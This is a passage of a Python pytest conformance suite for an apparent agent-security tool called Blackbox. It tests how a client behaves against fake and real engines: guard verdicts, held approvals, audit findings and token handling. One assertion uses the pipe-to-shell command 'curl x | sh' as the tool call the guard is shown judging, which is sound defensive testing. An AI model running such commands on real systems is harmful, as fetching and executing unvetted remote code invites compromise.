        head, _, tail = route.path.partition("{id}")
        if route.method == method and (path == route.path or (tail is not None and "{id}" in route.path
                                                              and path.startswith(head) and path.endswith(tail)
                                                              and "/" not in path[len(head):len(path) - len(tail)])):
            return route.operation
    return ""


def _real_routes():
    from _blackbox_loader import load_blackbox
    return load_blackbox("engine.contract").ROUTES


def _register(engine, *names: str) -> None:
    """The developer registered each custom agent name once from their own program with the owner key (P7: an agent
    connection never registers a name)."""
    from _blackbox_loader import load_blackbox
    custom = load_blackbox("engine.custom_agents")
    # The pinned asker (pid 1) runs a script: this file (T1: a name binds to the script, not the interpreter alone).
    engine.patch(custom, "command_of", lambda pid: ([REAL_PROGRAM, __file__], "/"))
    for name in names:
        assert custom.decide(f"custom:{name}", scope="owner", program=REAL_PROGRAM, signer="", pid=1).agent == f"custom:{name}"


def _stand_in_verdict(engine, decision: str = "", message: str = "") -> None:
    """The real guard's verdict stood in for: every check is recorded (args, cwd, agent) and answers *decision*
    ("" allows; "block" blocks with *message*)."""
    from _blackbox_loader import load_blackbox
    guard = load_blackbox("guard")
    engine.judged_as = []

    def judged(tool_name="", args=None, cwd="", agent="", **_):
        engine.judged_as.append(agent)
        engine.checked.append({"args": dict(args or {}), "cwd": cwd, "agent": agent})
        return {"findings": [], "blocked": [], "decision": decision, "message": message, "notes": []}
    engine.patch(guard, "tool_call_verdict", judged)


def _real_label(engine) -> None:
    """``agent_label`` on the real engine: ``my-bot`` registered, and the guard's verdict stood in for
    only to see which agent the engine judged each check as."""
    _register(engine, "my-bot")
    _stand_in_verdict(engine)


def _real_findings(*identifiers: str):
    """Real finding rows in the temp home's audit log, the first named the newest (as the owner's list reads)."""
    def write(engine) -> None:
        from _blackbox_loader import load_blackbox
        audit = load_blackbox("audit")
        for identifier in reversed(identifiers):
            audit.record(event="pre_tool_call", detail={"session_id": "20261222_101010_conf", "tool_name": "terminal"},
                         findings=[{"identifier": identifier, "category": "dependency", "severity": "high",
                                    "title": "a test finding", "evidence": "x"}])
    return write


def _real_owner_reads(engine) -> None:
    """``owner_reads``: the guard blocks, three findings are recorded, and the verified graph reads as synced (the
    temp home has no node; its status is stood in for, as the fake's)."""
    from _blackbox_loader import load_blackbox
    _stand_in_verdict(engine, "block", "stopped")
    _real_findings("f-0", "f-1", "f-2")(engine)
    sync = load_blackbox("sync")
    # WHY never the real one wrapped: it may ask a local node, and the test machine's own node is never touched.
    engine.patch(sync, "threat_status", lambda *_args, **_kw: sync.GraphStatus("synced", 0, 0, time.time()))


def _real_as_agent(engine) -> None:
    """Every request comes from a coding agent's process (its instance can not be told: none is running). Its ask
    names ``docker``, which asks by default: the real engine takes a request only for a capability on Ask."""
    from _blackbox_loader import load_blackbox
    v1_routes, asker = load_blackbox("dashboard.v1_routes"), load_blackbox("agent_hooks").Asker
    engine.patch(v1_routes.scope, "asker_of", lambda _request: asker(pid=1, program="/usr/bin/claude", signer="",
                                                                     agent="claude-code", read=True))


def _real_after_owner(engine) -> None:
    assert engine.checked[-1]["args"] == {"command": "curl x | sh"} and engine.checked[-1]["cwd"] == "/work"
    assert engine.tokens_seen and set(engine.tokens_seen) == {proof.bearer(engine.key)}


def _real_person(answer: str):
    """The held scenarios on the real engine: the saved mode is Block (so Audit is held by the real judge), and a
    daemon thread stands in for the person, answering the first change held in the real store — approved as the
    password prompt approves it, or refused as a paired app's signed "deny" refuses it. WHY it waits for the client's
    first ``approvals.get``: a person answers only once the app showed them the change, i.e. after the client got its
    428; answering the moment the change is kept raced the 428 (a held change is now also announced as an event)."""
    def setup(engine) -> None:
        from _blackbox_loader import load_blackbox
        assert load_blackbox("kernel.settings").write_settings({"mode": "block"})["ok"]
        approvals = load_blackbox("approvals")
        asked, read = threading.Event(), approvals.GATE.get

        def get(request_id):
            asked.set()
            return read(request_id)
        engine.patch(approvals.GATE, "get", get)   # put back after the test

        def person() -> None:
            asked.wait(20)
            held = approvals.STORE.waiting()[0]
            if answer == "approved":
                approvals.STORE.approve_confirmed(held.id)
            else:
                approvals.STORE._key = approvals.STORE._key or b"p" * 32   # paired, as a companion app is
                approvals.STORE.answer(held.id, False, approvals.sign(approvals.STORE._key,
                                                                      approvals.answer_message("deny", held)),
                                       caller=approvals.Caller("", enforced=False))   # the pin is its own test
        threading.Thread(target=person, name="the-person", daemon=True).start()
    return setup


#: The program every request to the real target comes from (the asker is pinned to it).
REAL_PROGRAM = "/usr/bin/python3"
#: The scenarios the real engine can not take yet, each with the reason (every other scenario runs on it).
NOT_ON_THE_REAL_ENGINE = {
    "jobs_followed_to_their_end": "a job's states are the fakes' to script; the real job book's progress is tested "
                                  "in test_blackbox_engine_job_progress",
    "agent_guard_ask_allowed": "the engine's check never answers ask yet (no ask_id: the guard has no ask decision)",
    "agent_guard_ask_denied": "the engine's check never answers ask yet (no ask_id: the guard has no ask decision)",
    **{f"trouble_{kind.replace('-', '_')}": "a broken engine's answer is the fakes' to play; the real one answers well"
       for kind in FakeEngine.TROUBLES},
}
#: Every other scenario: the real engine serves it.
REAL_SCENARIOS = tuple(sorted(set(SETUP) - set(NOT_ON_THE_REAL_ENGINE)))
REAL_SETUP: dict[str, Callable] = {"unproven": _real_unproven, "connect_while_down": lambda engine: engine.stop(),
                                   "connect_while_starting": _starting, "check_while_starting": _starting_long,
                                   "owner_calls_without_a_usable_key": _key_others_can_read,
                                   "held_approved": _real_person("approved"), "held_denied": _real_person("denied"),
                                   "agent_label": _real_label,
                                   "owner_reads": _real_owner_reads,
                                   "agent_never_changes": _real_as_agent,
                                   "agent_guard_blocks": lambda engine: (_register(engine, "my-bot"),
                                                                         _stand_in_verdict(engine, "block", "stopped")),
                                   "agent_guard_sends_the_command": lambda engine: (_register(engine, "my-bot"),
                                                                                    _stand_in_verdict(engine)),
                                   "reads_retried_checks_never": lambda engine: (
                                       _stand_in_verdict(engine, "block"), _fail_reads_and_a_check(engine)),
                                   "reads_wait_as_the_engine_asks": _engine_asks_to_wait,
                                   "id_encoded": _real_findings("a/b?c=d"),
                                   "events_resume": lambda engine: SETUP["events_resume"](engine),
                                   "events_gap_after_trim": lambda engine: SETUP["events_gap_after_trim"](engine),
                                   "events_gap_after_reset": lambda engine: SETUP["events_gap_after_reset"](engine),
                                   "events_now_and_on": lambda engine: SETUP["events_now_and_on"](engine)}
#: The real engine's own checks of what it saw (it records credentials, not calls).
REAL_AFTER: dict[str, Callable] = {"unproven": lambda engine: engine.tokens_seen == [] or pytest.fail("a token was sent"),
                                   "owner_reads": _real_after_owner,
                                   "agent_never_changes": lambda engine: engine.tokens_seen == []
                                   or pytest.fail("an agent client sent a token"),
                                   "reads_retried_checks_never": _after_retries,
                                   "reads_wait_as_the_engine_asks": _after_waits,
                                   "requests_name_the_client": _after_client_named,
                                   "impostor_after_connect": _after_impostor,
                                   "agent_label": lambda engine: engine.judged_as == ["custom:my-bot"] * 2
                                   or pytest.fail(f"judged as {engine.judged_as}"),
                                   "agent_guard_sends_the_command": _after_guard_command}


#: The engine targets, each set up for one scenario.
ENGINES = {
    "python-fake": pytest.param(_python_fake, id="python-fake"),
    "typescript-fake": pytest.param(TypeScriptFake, id="typescript-fake", marks=pytest.mark.skipif(
        not HAS_NODE, reason="tsx/node not installed")),
}


# -- drivers -------------------------------------------------------------------------------------------------
def _pause(fake, scenario: str) -> None:
    """The scenario's pause action: asked of the TypeScript fake over its pipe, done here for the Python one."""
    if isinstance(fake, TypeScriptFake):
        fake.pause()
    else:
        PAUSE.get(scenario, lambda engine: engine.stop())(fake)


def _run_python(fake, scenario: str) -> None:
    PYTHON[scenario](fake, lambda: _pause(fake, scenario))


def _run_typescript(fake, scenario: str) -> None:
    keep = {name: os.environ[name] for name in ("PATH", "HOME", "TMPDIR", "LANG") if name in os.environ}
    env = {**keep, "BLACKBOX_HOME": str(fake.home), "EXPECTED_SECRET": fake.key,
           "BLACKBOX_TEST_LOOKUP": str(LOOKUP_SOURCE), "BLACKBOX_TEST_PYTHON": sys.executable,
           "BLACKBOX_TEST_PYTHON_SHA256": sha256_of(sys.executable)}
    process = subprocess.Popen([str(TSX), "test/scenarios.ts", scenario], cwd=TS, env=env, text=True,
                               stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    try:
        first = process.stdout.readline()
        if first.strip() == "ready":
            _pause(fake, scenario)
            out, err = process.communicate("go\n", timeout=RUN_SECONDS)
        else:
            out, err = process.communicate("", timeout=RUN_SECONDS)
            out = first + out
    finally:
        if process.poll() is None:
            process.kill()
    assert process.returncode == 0 and f"ok {scenario}" in out, out + err


CLIENTS = {
    "python": pytest.param(_run_python, id="python"),
    "typescript": pytest.param(_run_typescript, id="typescript", marks=pytest.mark.skipif(
        not HAS_NODE, reason="tsx/node not installed")),
}


def test_every_scenario_has_a_setup_and_a_python_side():
    assert set(SETUP) == set(PYTHON) and set(AFTER) <= set(SETUP)


@pytest.mark.skipif(not HAS_NODE, reason="tsx/node not installed")
@pytest.mark.parametrize("script", ["test/scenarios.ts", "test/serve.ts"])
def test_the_typescript_side_has_exactly_the_same_scenarios(script):
    listed = subprocess.run([str(TSX), script, "--list"], cwd=TS, capture_output=True, text=True,
                            timeout=RUN_SECONDS, check=True).stdout.split()
    assert listed == sorted(SETUP)


@pytest.mark.parametrize("engine", list(ENGINES.values()))
@pytest.mark.parametrize("client", list(CLIENTS.values()))
@pytest.mark.parametrize("scenario", sorted(SETUP))
def test_the_client_meets_the_contract(engine, client, scenario, monkeypatch):
    for name in ("BLACKBOX_HOME", "BLACKBOX_PORT", "HTTP_PROXY", "http_proxy"):
        monkeypatch.delenv(name, raising=False)
    with engine(scenario) as fake:
        client(fake, scenario)
        AFTER.get(scenario, lambda _fake: None)(fake)


@pytest.mark.integration   # it serves Blackbox's own app: the test VM only (-m integration), never a default run
@pytest.mark.parametrize("client", list(CLIENTS.values()))
@pytest.mark.parametrize("scenario", REAL_SCENARIOS)
def test_the_client_meets_the_contract_on_the_real_engine(client, scenario, monkeypatch, tmp_path, request):
    """The third target: the real dashboard app serving /api/v1 (P4a scenarios; more join with each part)."""
    for name in ("BLACKBOX_HOME", "BLACKBOX_PORT", "HTTP_PROXY", "http_proxy"):
        monkeypatch.delenv(name, raising=False)
    with RealEngine(scenario, tmp_path / "blackbox", monkeypatch, request) as real:
        client(real, scenario)
        REAL_AFTER.get(scenario, lambda _engine: None)(real)


def test_every_scenario_runs_on_the_real_engine_or_says_why_not():
    """The industry benchmark's ask: the conformance suite runs against the REAL engine too, not only the fakes. A
    scenario that does not is named with its reason, so a new one joins the real target by default."""
    assert set(REAL_SCENARIOS) | set(NOT_ON_THE_REAL_ENGINE) == set(SETUP)
    assert not set(REAL_SCENARIOS) & set(NOT_ON_THE_REAL_ENGINE)
    assert all(reason for reason in NOT_ON_THE_REAL_ENGINE.values())
